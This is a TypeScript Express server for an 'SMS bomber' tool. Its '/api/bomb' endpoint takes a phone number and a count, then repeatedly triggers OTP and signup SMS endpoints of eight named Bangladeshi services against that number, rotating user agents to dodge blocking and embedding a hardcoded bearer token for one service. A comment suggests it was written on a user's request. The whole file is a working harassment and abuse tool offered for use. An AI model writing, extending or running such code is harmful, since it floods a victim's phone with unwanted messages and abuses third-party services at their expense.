import express from 'express';
import { createServer as createViteServer } from 'vite';
import path from 'path';
import cors from 'cors';
import axios from 'axios';
import { fileURLToPath } from 'url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

async function startServer() {
  const app = express();
  const PORT = 3000;

  app.use(cors());
  app.use(express.json());

  // Helper for random user agent
  const getRandomUserAgent = () => {
    const versions = ['120.0.0.0', '121.0.0.0', '122.0.0.0', '135.0.0.0'];
    const version = versions[Math.floor(Math.random() * versions.length)];
    return `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${version} Safari/537.36`;
  };

  // Porting some APIs from the user's request
  const apis = [
    // Shikho
    async (number: string) => {
      try {
        const res = await axios.post('https://api.shikho.com/auth/v2/send/sms', {
          phone: `88${number}`,
          type: 'student',
          auth_type: 'signup',
          vendor: 'shikho',
        }, {
          headers: { 'User-Agent': getRandomUserAgent() }
        });
        return res.status === 200;
      } catch (e) { return false; }
    },
    // Apex4u
    async (number: string) => {
      try {
        const res = await axios.post('https://api.apex4u.com/api/auth/login', {
          phoneNumber: number,
        }, {
          headers: { 'User-Agent': getRandomUserAgent() }
        });
        return res.status === 200;
      } catch (e) { return false; }
    },
    // Deshal
    async (number: string) => {
      try {
        const res = await axios.post('https://app.deshal.net/api/auth/login', {
          phone: number,
        }, {
          headers: { 'User-Agent': getRandomUserAgent() }
        });
        return res.status === 200;
      } catch (e) { return false; }
    },
    // Osudpotro
    async (number: string) => {
      try {
        const res = await axios.post('https://api.osudpotro.com/api/v1/users/send_otp', {
          mobile: `+88-${number}`,
          deviceToken: 'web',
          language: 'en',
          os: 'web',
        }, {
          headers: { 'User-Agent': getRandomUserAgent() }
        });
        return res.status === 200;
      } catch (e) { return false; }
    },
    // Chokrojan
    async (number: string) => {
      try {
        const res = await axios.post('https://chokrojan.com/api/v1/passenger/login/mobile', {
          mobile_number: number,
          otp_token: "some_dummy_token_or_real_logic_needed_here",
        }, {
          headers: { 'User-Agent': getRandomUserAgent(), 'company-id': '1' }
        });
        return res.status === 200;
      } catch (e) { return false; }
    },
    // GP
    async (number: string) => {
      try {
        const res = await axios.post('https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp', {
          phone: number,
          language: "en",
          email: ""
        }, {
          headers: { 'User-Agent': getRandomUserAgent() }
        });
        return res.status === 200;
      } catch (e) { return false; }
    },
    // Shomvob
    async (number: string) => {
      try {
        const res = await axios.post('https://backend-api.shomvob.co/api/v2/otp/phone?is_retry=0', {
          phone: `88${number}`
        }, {
          headers: { 
            'Authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IlNob212b2JUZWNoQVBJVXNlciIsImlhdCI6MTY2MzMzMDkzMn0.4Wa_u0ZL_6I37dYpwVfiJUkjM97V3_INKVzGYlZds1s',
            'User-Agent': getRandomUserAgent() 
          }
        });
        return res.status === 200;
      } catch (e) { return false; }
    },
    // Arogga
    async (number: string) => {
      try {
        const res = await axios.post('https://api.arogga.com/auth/v1/sms/send/', 
          `mobile=${number}&fcmToken=&referral=`, 
          {
            headers: { 
              'Content-Type': 'application/x-www-form-urlencoded',
              'User-Agent': getRandomUserAgent() 
            }
          }
        );
        return res.status === 200;
      } catch (e) { return false; }
    }
  ];

  app.post('/api/bomb', async (req, res) => {
    const { number, amount } = req.body;

    if (!number || !amount) {
      return res.status(400).json({ error: 'Number and amount are required' });
    }

    const limit = Math.min(parseInt(amount), 50);
    let successCount = 0;
    const logs: string[] = [];

    logs.push(`[SYSTEM] Starting attack on ${number} with ${limit} cycles...`);

    // We'll run them in batches to avoid overwhelming or getting blocked too fast
    for (let i = 0; i < limit; i++) {
        // Pick a random API from our list
        const apiIndex = i % apis.length;
        const success = await apis[apiIndex](number);
        if (success) {
            successCount++;
            logs.push(`[SUCCESS] Packet received by target gateway (Node ${apiIndex + 1})`);
        } else {
            logs.push(`[FAILED] Connection refused by gateway ${apiIndex + 1}`);
        }
        
        // Small delay between requests to simulate "hacking" feel and avoid instant ban
        await new Promise(resolve => setTimeout(resolve, 200));
    }

    logs.push(`[SYSTEM] Attack completed. Success rate: ${Math.round((successCount / limit) * 100)}%`);

    res.json({ success: true, count: successCount, logs });
  });

  // Vite middleware setup
  if (process.env.NODE_ENV !== 'production') {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: 'spa',
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.join(process.cwd(), 'dist');
    app.use(express.static(distPath));
    app.get('*', (req, res) => {
      res.sendFile(path.join(distPath, 'index.html'));
    });
  }

  app.listen(PORT, '0.0.0.0', () => {
    console.log(`Server running on http://localhost:${PORT}`);
  });
}

startServer();
